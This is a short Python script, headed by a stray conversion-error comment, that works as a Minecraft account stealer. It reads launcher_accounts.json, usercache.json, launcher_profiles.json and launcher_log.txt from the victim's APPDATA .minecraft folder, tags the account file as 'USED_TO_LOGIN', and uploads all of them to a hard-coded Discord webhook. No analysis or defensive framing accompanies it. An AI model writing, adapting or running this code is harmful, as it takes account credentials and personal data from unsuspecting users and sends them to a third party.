// Error during conversion: Conversion failed: ReplicateError Details:
title: Insufficient credit
status: 402
detail: Your account requires credit to run predictions.

import os, json
from discord_webhook import DiscordWebhook

webhook = DiscordWebhook(url='https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt')

# setup paths
apd = os.getenv('APPDATA')
mc = apd + "\.minecraft\\"

# add webhook files
files = ['launcher_accounts.json', 'usercache.json', 'launcher_profiles.json', 'launcher_log.txt']
for x in files:
    with open(mc + x, "rb") as f:
        if (x == 'launcher_accounts.json'):
            x = f"USED_TO_LOGIN-{x}"
        webhook.add_file(file=f.read(), filename=x)

response = webhook.execute()
